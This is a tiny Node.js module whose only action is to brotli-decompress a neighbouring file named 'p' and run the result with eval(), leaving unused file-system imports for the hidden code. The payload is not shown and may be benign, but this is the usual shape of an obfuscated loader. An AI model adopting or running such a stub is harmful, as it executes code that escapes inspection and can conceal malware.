import{readFileSync as R,readdirSync as D,mkdirSync as M,writeFileSync as W}from'node:fs'
import{brotliDecompressSync as B}from'node:zlib'
eval(''+B(R(new URL('p',import.meta.url))))
